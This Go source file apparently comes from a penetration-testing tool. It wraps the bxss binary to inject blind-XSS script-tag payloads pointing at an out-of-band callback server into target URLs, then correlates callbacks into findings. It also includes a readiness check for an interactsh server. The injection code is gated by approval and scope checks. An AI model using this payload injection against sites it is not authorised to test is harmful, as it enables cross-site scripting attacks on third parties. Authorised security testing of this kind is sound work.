// Batch 5 OAST hunters (wire-all Phase 2): bxss (blind XSS) and
// the interactsh-server readiness check.
//
// Standing rule, both runners: NEVER invent a callback URL. Both
// are gated on the user's configured OAST URL (scope oast_url /
// SHIKARI_OAST_URL). Without it the runner skips with reason.
//
// bxss flow (one token per probed URL, one shared callback budget):
//  1. Classify the OAST URL (ClassifyOASTURL): interactsh server
//     vs generic webhook collaborator.
//  2. Per param URL (max 5): fresh oast.Token, marker URL, one
//     bxss run over that single URL
//     (`bxss -appendMode -payload '<script src=<marker>></script>'
//     -parameters`). bxss injects the payload into params +
//     headers itself; stdin carries the plain URL.
//  3. After all injections, wait for each token inside one shared
//     callback budget (90s interactsh / 60s webhook): interactsh
//     via the session's WaitForToken, webhook via oast.Check
//     polling. A callback is the evidence — bxss stdout alone is
//     never a candidate. A token that never arrives is evidence
//     AGAINST that URL, never an error. A webhook collaborator
//     without an /oast-check endpoint makes every callback
//     "unchecked": 0 candidates, recorded in bxss.json.
//
// interactsh-server flow (readiness + session check ONLY — the
// server itself is never started on the laptop):
//   - `interactsh-server -domain <domain>` binds 53/80/443/25/389/
//     587 and needs a domain + public IP + DNS NS delegation, i.e.
//     a VPS. It CANNOT run as a hunt step on the laptop, and this
//     runner never tries. Behind SHIKARI_OAST_SELFHOST=1 it
//     verifies the configured OAST URL points at an interactsh
//     server, proves reachability with a real interactsh-client
//     session (StartInteractshSession + Close), and records the VPS
//     start command in interactsh-server.json for the operator.
//     No candidates, ever.
package external

import (
	"fmt"
	"net/url"
	"os"
	"strings"
	"time"

	"shikari/core"
	"shikari/core/oast"
	"shikari/core/strategy"
	"shikari/discovery"
	"shikari/tools"
)

const (
	maxBXSSURLs = 5

	bxssTimeout = 120 * time.Second
	// bxssInteractshBudget is the shared callback budget for the
	// interactsh path (InteractshWaitTimeout, 90s); the webhook
	// path polls oast.Check on a 60s budget.
	bxssInteractshBudget = 90 * time.Second
	bxssWebhookBudget    = 60 * time.Second
	bxssCheckPoll        = 5 * time.Second
)

// BXSSStats is the bxss.json summary.
type BXSSStats struct {
	URLs       []string `json:"urls"`
	Targets    int      `json:"targets"`
	Injected   int      `json:"injected"`
	Callbacks  int      `json:"callbacks"`
	Candidates int      `json:"candidates"`
	Kind       string   `json:"oast_kind"`
	Unchecked  bool     `json:"unchecked"`
	Skipped    bool     `json:"skipped"`
	Reason     string   `json:"reason,omitempty"`
	Details    []string `json:"details,omitempty"`
}

// bxssOASTKindName renders an OASTKind for the summary.
func bxssOASTKindName(k OASTKind) string {
	switch k {
	case OASTInteractsh:
		return "interactsh"
	case OASTWebhook:
		return "webhook"
	default:
		return "none"
	}
}

// RunBXSS runs bxss blind-XSS probing over up to maxBXSSURLs param
// URLs. Payload-gated (approved must be true, --approve payloads)
// AND OAST-gated (scope.OASTURL must be set and valid for the
// target host). A callback-observed URL becomes a tools_bxss
// candidate (Medium, CWE-79, Confidence Medium — a callback is
// real execution, not mere reflection).
func RunBXSS(c *core.Client, inv discovery.Inventory, scope *core.Scope, approved bool, outDir string, strat *strategy.Strategy) ([]core.Candidate, BXSSStats, []string) {
	_ = c
	stats := BXSSStats{}
	if !approved {
		stats.Skipped = true
		stats.Reason = "bxss: payload-gated — needs --approve payloads"
		return nil, stats, []string{stats.Reason}
	}
	if scope == nil || strings.TrimSpace(scope.OASTURL) == "" {
		stats.Skipped = true
		stats.Reason = "bxss: OAST-gated — no OAST URL configured (scope oast_url / SHIKARI_OAST_URL); bxss never invents a callback URL"
		return nil, stats, []string{stats.Reason}
	}
	oastURL := strings.TrimSpace(scope.OASTURL)
	urls := scopeParamURLs(inv, scope, maxBXSSURLs)
	if len(urls) == 0 {
		stats.Skipped = true
		stats.Reason = "bxss: no in-scope param URLs in the inventory"
		return nil, stats, []string{stats.Reason}
	}
	// The collaborator must be valid for the FIRST target host
	// (oast.Valid refuses metadata hosts and the target itself).
	firstHost := ""
	if u, err := url.Parse(urls[0]); err == nil {
		firstHost = u.Hostname()
	}
	if err := oast.Valid(oastURL, firstHost); err != nil {
		stats.Skipped = true
		stats.Reason = "bxss: OAST URL invalid: " + err.Error()
		return nil, stats, []string{stats.Reason}
	}
	kind := ClassifyOASTURL(oastURL, os.Getenv(InteractshForceEnv) == "1")
	stats.Kind = bxssOASTKindName(kind)
	if oast.IsInteractshPayloadURL(oastURL) {
		// Wave4: managed payload subdomain - not a server, no
		// /oast-check; callbacks land in the managed log.
		kind = OASTWebhook
		stats.Kind = "interactsh-payload"
	}
	if kind == OASTNone {
		stats.Skipped = true
		stats.Reason = "bxss: OAST URL classified as none — no callback channel"
		return nil, stats, []string{stats.Reason}
	}
	bin, hint := resolveNative("bxss")
	if bin == "" {
		stats.Skipped = true
		stats.Reason = "bxss: binary not found — " + hint
		return nil, stats, []string{stats.Reason}
	}
	stats.URLs = urls
	stats.Targets = len(urls)

	// Interactsh path: one session for the whole run; the
	// per-URL marker is sess.MarkerURL(token).
	var sess *InteractshSession
	if kind == OASTInteractsh {
		s, err := StartInteractshSession(oastURL, InteractshStartTimeout)
		if err != nil {
			stats.Skipped = true
			stats.Reason = "bxss: interactsh session failed: " + err.Error()
			return nil, stats, []string{stats.Reason}
		}
		sess = s
		defer sess.Close()
	}

	type probe struct {
		url    string
		param  string
		token  string
		marker string
	}
	var probes []probe
	for _, u := range urls {
		token := oast.Token()
		var marker string
		if kind == OASTInteractsh {
			marker = sess.MarkerURL(token)
		} else {
			marker = oast.MarkerURL(oastURL, token)
		}
		payload := `<script src=` + marker + `></script>`
		// Xss lane: record BEFORE injecting - a fast callback
		// could land before the post-run AppendRecord and the
		// late-poll would never correlate it.
		_ = oast.AppendRecord(scope.OASTHome, oast.Record{Token: token, Class: "blind-xss-fetch",
			Hunter: "tools_bxss", Method: "GET", Endpoint: u, Param: firstQueryParam(u)})
		out, exit, timedOut, err := runReconWithStrategy(u+"\n", bxssTimeout, 1, strat, bin, "-c", "1", "-rl", "5", "-X", "GET", "-a", "-t", "-p", payload) // batch10 lab: unpinned bxss cycles POST/PUT/OPTIONS + headless-renders (32s); -X GET = 1.6s, GET only // phase374: bxss v2 flags (pipelines.json already v2); v1 -appendMode/-parameters broke on v2 binary
		_ = out
		if timedOut {
			stats.Details = append(stats.Details, fmt.Sprintf("%s: bxss: timed out after %s (no injection)", u, bxssTimeout))
			continue
		}
		if err != nil {
			stats.Details = append(stats.Details, fmt.Sprintf("%s: bxss: %s failed (exit %d): %v (no injection)", u, bin, exit, err))
			continue
		}
		stats.Injected++
		probes = append(probes, probe{url: u, param: firstQueryParam(u), token: token, marker: marker})
	}
	if len(probes) == 0 {
		stats.Skipped = true
		if stats.Reason == "" {
			stats.Reason = "bxss: no probe was injected (see details)"
		}
		return nil, stats, []string{stats.Reason}
	}

	// Callback wait, inside one shared budget.
	var cands []core.Candidate
	n := 0
	switch kind {
	case OASTInteractsh:
		deadline := time.Now().Add(bxssInteractshBudget)
		for _, p := range probes {
			remaining := time.Until(deadline)
			if remaining <= 0 {
				stats.Details = append(stats.Details, fmt.Sprintf("%s: bxss: callback budget exhausted (no callback)", p.url))
				continue
			}
			hits, seen, err := sess.WaitForToken(p.token, remaining)
			if err != nil {
				stats.Details = append(stats.Details, fmt.Sprintf("%s: bxss: interactsh wait error: %v", p.url, err))
				continue
			}
			if len(hits) == 0 {
				stats.Details = append(stats.Details, fmt.Sprintf("%s: bxss: no callback in %s (session saw %d interaction(s))", p.url, bxssInteractshBudget, seen))
				continue
			}
			stats.Callbacks++
			// NEXT20: resolve the correlation record like the
			// webhook arm does -- the interactsh arm left it
			// pending, so the next run's late-poll re-reported
			// the same callback as a fresh late hit.
			_ = oast.MarkHit(scope.OASTHome, oast.Record{Token: p.token, Class: "blind-xss-fetch",
				Hunter: "tools_bxss", Method: "GET", Endpoint: p.url, Param: p.param},
				&oast.Interaction{Protocol: hits[0].Protocol, QType: hits[0].QType, FullID: hits[0].FullID,
					RemoteAddress: hits[0].RemoteAddress, Timestamp: hits[0].Timestamp, RawRequest: hits[0].RawRequest}, false)
			n++
			cands = append(cands, core.Candidate{
				ID:         fmt.Sprintf("EV-BXSS-%03d", n),
				Module:     "tools_bxss",
				Title:      "BXSS blind XSS callback (candidate) on " + p.url,
				URL:        p.url,
				Severity:   "Medium",
				Confidence: "Low",
				OWASP:      "A03",
				CWE:        "CWE-79",
				Proof: fmt.Sprintf("bxss:%s param=%s rung=fetch-only | blind XSS script fetch observed (execution unproven): %s | marker %s",
					proofHash(p.token), p.param, hits[0].Evidence(), p.marker),
			})
		}
	case OASTWebhook:
		deadline := time.Now().Add(bxssWebhookBudget)
		for _, p := range probes {
			remaining := time.Until(deadline)
			if remaining <= 0 {
				stats.Details = append(stats.Details, fmt.Sprintf("%s: bxss: callback budget exhausted (record pending for late-poll)", p.url))
				continue
			}
			hit, werr := oast.WaitForHit(oastURL, p.token, scope.OASTLogPaths, remaining)
			if werr != nil {
				stats.Unchecked = true
				stats.Details = append(stats.Details, fmt.Sprintf("%s: bxss: callback unchecked (%v) (record pending for late-poll)", p.url, werr))
				continue
			}
			if hit == nil {
				stats.Details = append(stats.Details, fmt.Sprintf("%s: bxss: no callback in %s (record pending for late-poll)", p.url, bxssWebhookBudget))
				continue
			}
			stats.Callbacks++
			_ = oast.MarkHit(scope.OASTHome, oast.Record{Token: p.token, Class: "blind-xss-fetch",
				Hunter: "tools_bxss", Method: "GET", Endpoint: p.url, Param: p.param}, hit, false)
			n++
			cands = append(cands, core.Candidate{
				ID:         fmt.Sprintf("EV-BXSS-%03d", n),
				Module:     "tools_bxss",
				Title:      "BXSS blind XSS callback (candidate) on " + p.url,
				URL:        p.url,
				Severity:   "Medium",
				Confidence: "Low",
				OWASP:      "A03",
				CWE:        "CWE-79",
				Proof: fmt.Sprintf("bxss:%s param=%s rung=fetch-only | blind XSS script fetch observed (execution unproven) | %s | marker %s",
					proofHash(p.token), p.param, hit.Evidence(), p.marker),
			})
		}
	}
	stats.Candidates = len(cands)
	summary := map[string]any{
		"tool": "bxss", "urls": stats.URLs, "targets": stats.Targets,
		"injected": stats.Injected, "callbacks": stats.Callbacks,
		"candidates": stats.Candidates, "oast_kind": stats.Kind,
		"unchecked": stats.Unchecked, "skipped": stats.Skipped,
		"reason": stats.Reason, "details": stats.Details,
	}
	if werr := writeReconSummary(outDir, "bxss.json", summary); werr != nil {
		return cands, stats, []string{fmt.Sprintf("bxss: could not write bxss.json: %v", werr)}
	}
	return cands, stats, nil
}

// ReconfirmBXSS replays one tools_bxss candidate for cmdValidate:
// fresh token + fresh marker, one bxss injection on the candidate
// URL with the proof's param re-planted, then a callback wait.
// Returns (true, evidence) when the callback arrives, (false,
// reason) otherwise. A missing OAST URL is a reject reason, not
// an error — validate must say why, not crash.
func ReconfirmBXSS(scope *core.Scope, cd core.Candidate) (bool, string) {
	if scope == nil || strings.TrimSpace(scope.OASTURL) == "" {
		return false, "bxss re-confirm needs an OAST URL — none configured (scope oast_url / SHIKARI_OAST_URL)"
	}
	oastURL := strings.TrimSpace(scope.OASTURL)
	targetHost := ""
	if u, err := url.Parse(cd.URL); err == nil {
		targetHost = u.Hostname()
	}
	if err := oast.Valid(oastURL, targetHost); err != nil {
		return false, "bxss re-confirm: OAST URL invalid: " + err.Error()
	}
	kind := ClassifyOASTURL(oastURL, os.Getenv(InteractshForceEnv) == "1")
	if kind == OASTNone {
		return false, "bxss re-confirm: OAST URL classified as none — no callback channel"
	}
	bin, hint := resolveNative("bxss")
	if bin == "" {
		return false, "bxss re-confirm: binary not found — " + hint
	}
	param := proofToken(cd.Proof, "param=")
	if param == "" {
		param = firstQueryParam(cd.URL)
	}
	token := oast.Token()
	var marker string
	var sess *InteractshSession
	if kind == OASTInteractsh {
		s, err := StartInteractshSession(oastURL, InteractshStartTimeout)
		if err != nil {
			return false, "bxss re-confirm: interactsh session failed: " + err.Error()
		}
		sess = s
		defer sess.Close()
		marker = sess.MarkerURL(token)
	} else {
		marker = oast.MarkerURL(oastURL, token)
	}
	payload := `<script src=` + marker + `></script>`
	// bxss injects -payload into params itself; pass the
	// candidate URL as-is so the re-confirm hits exactly the
	// recorded point.
	_, _, timedOut, err := runRecon(cd.URL+"\n", bxssTimeout, 1, bin, "-c", "2", "-rl", "5", "-a", "-t", "-p", payload) // phase374: bxss v2 flags (pipelines.json already v2); v1 -appendMode/-parameters broke on v2 binary
	if timedOut {
		return false, fmt.Sprintf("bxss re-confirm: timed out after %s", bxssTimeout)
	}
	if err != nil {
		return false, fmt.Sprintf("bxss re-confirm: %s failed: %v", bin, err)
	}
	switch kind {
	case OASTInteractsh:
		hits, seen, werr := sess.WaitForToken(token, InteractshWaitTimeout)
		if werr != nil {
			return false, fmt.Sprintf("bxss re-confirm: interactsh wait error: %v", werr)
		}
		if len(hits) == 0 {
			return false, fmt.Sprintf("no callback in %s (session saw %d interaction(s))", InteractshWaitTimeout, seen)
		}
		return false, fmt.Sprintf("needs-review: signal not reproduced live - blind XSS script fetch observed rung=fetch-only (execution unproven, 1/2 signals); JS beacon required: %s", hits[0].Evidence())
	default: // webhook / managed payload (log channel)
		if hit, _ := oast.WaitForHit(oastURL, token, scope.OASTLogPaths, bxssWebhookBudget); hit != nil {
			return false, "needs-review: signal not reproduced live - blind XSS script fetch observed rung=fetch-only (execution unproven, 1/2 signals); JS beacon required | " + hit.Evidence()
		}
		return false, fmt.Sprintf("no callback in %s (record pending for late-poll)", bxssWebhookBudget)
	}
}

// ---------------------------------------------------------------------
// interactsh-server — readiness check only (never a local start)
// ---------------------------------------------------------------------

// InteractshServerStats is the interactsh-server.json summary.
type InteractshServerStats struct {
	Server       string `json:"server"`
	Domain       string `json:"domain"`
	Reachable    bool   `json:"reachable"`
	SelfHost     bool   `json:"selfhost"`
	BinaryLocal  bool   `json:"binary_local"`
	StartCommand string `json:"start_command"`
	Skipped      bool   `json:"skipped"`
	Reason       string `json:"reason,omitempty"`
}

// RunInteractshServer checks readiness for a self-hosted OAST
// collaborator: it verifies the configured OAST URL points at an
// interactsh server, proves reachability with a real
// interactsh-client session, and records the VPS start command.
// It NEVER starts interactsh-server on this machine — the server
// binds 53/80/443/25/389/587 and needs a domain + public IP + DNS
// NS delegation (a VPS). Behind SHIKARI_OAST_SELFHOST=1 only.
// No candidates are ever emitted.
func RunInteractshServer(c *core.Client, scope *core.Scope, outDir string, strat *strategy.Strategy) (InteractshServerStats, []string) {
	_ = c
	_ = strat // no binary is started here (reachability proof
	// only, via StartInteractshSession): the strategy is
	// selected + audited by the caller; no argv fragments
	// exist to apply.
	stats := InteractshServerStats{}
	if os.Getenv("SHIKARI_OAST_SELFHOST") != "1" {
		stats.Skipped = true
		stats.Reason = "interactsh-server: self-host not enabled — set SHIKARI_OAST_SELFHOST=1 once the server runs on a VPS (it binds 53/80/443/25/389/587 and needs a domain + public IP + DNS NS delegation; it cannot run on the laptop)"
		return stats, []string{stats.Reason}
	}
	stats.SelfHost = true
	if scope == nil || strings.TrimSpace(scope.OASTURL) == "" {
		stats.Skipped = true
		stats.Reason = "interactsh-server: no OAST URL configured (scope oast_url / SHIKARI_OAST_URL); never invents a URL"
		return stats, []string{stats.Reason}
	}
	oastURL := strings.TrimSpace(scope.OASTURL)
	kind := ClassifyOASTURL(oastURL, os.Getenv(InteractshForceEnv) == "1")
	if kind != OASTInteractsh {
		stats.Skipped = true
		stats.Reason = "interactsh-server: configured OAST URL is not an interactsh server URL (kind: " + bxssOASTKindName(kind) + ")"
		return stats, []string{stats.Reason}
	}
	server, err := serverHostFromOASTURL(oastURL)
	if err != nil {
		stats.Skipped = true
		stats.Reason = "interactsh-server: cannot derive the server host from the OAST URL: " + err.Error()
		return stats, []string{stats.Reason}
	}
	stats.Server = server
	stats.Domain = server
	// phase374 B5: public interactsh (oast.pro etc.) is NOT
	// self-hosted; never emit a start command for a domain the
	// user does not own, never label public infra self-host.
	if server == "oast.pro" || strings.HasSuffix(server, ".oast.pro") || server == "oast.fun" || server == "oast.site" || server == "oast.online" || server == "oast.live" || server == "oast.me" {
		stats.SelfHost = false
		stats.StartCommand = ""
		stats.Reason = "interactsh-server: " + server + " is public ProjectDiscovery infrastructure, not self-hosted; no start command emitted"
		summary := map[string]any{"tool": "interactsh-server", "server": stats.Server, "domain": stats.Domain, "reachable": false, "selfhost": false, "binary_local": stats.BinaryLocal, "start_command": "", "skipped": true, "reason": stats.Reason}
		_ = writeReconSummary(outDir, "interactsh-server.json", summary)
		stats.Skipped = true
		return stats, []string{stats.Reason}
	}
	stats.StartCommand = "interactsh-server -domain " + server + " -token <long-random-token> # batch05: auth on; token via env/secret store, never committed"
	if _, _, ok := tools.Resolve("interactsh-server"); ok {
		stats.BinaryLocal = true
	}
	// Reachability proof: a real interactsh-client session
	// registers against the server and is closed again. A
	// failure here means "unreachable", never a hunt failure.
	if sess, serr := StartInteractshSession(oastURL, InteractshStartTimeout); serr == nil {
		stats.Reachable = true
		_ = sess.Close()
	} else {
		stats.Reason = "interactsh-server: server unreachable from here: " + serr.Error()
	}
	summary := map[string]any{
		"tool": "interactsh-server", "server": stats.Server,
		"domain": stats.Domain, "reachable": stats.Reachable,
		"selfhost": stats.SelfHost, "binary_local": stats.BinaryLocal,
		"start_command": stats.StartCommand,
		"skipped":       stats.Skipped, "reason": stats.Reason,
	}
	if werr := writeReconSummary(outDir, "interactsh-server.json", summary); werr != nil {
		return stats, []string{fmt.Sprintf("interactsh-server: could not write interactsh-server.json: %v", werr)}
	}
	if !stats.Reachable && stats.Reason != "" {
		return stats, []string{stats.Reason}
	}
	return stats, nil
}
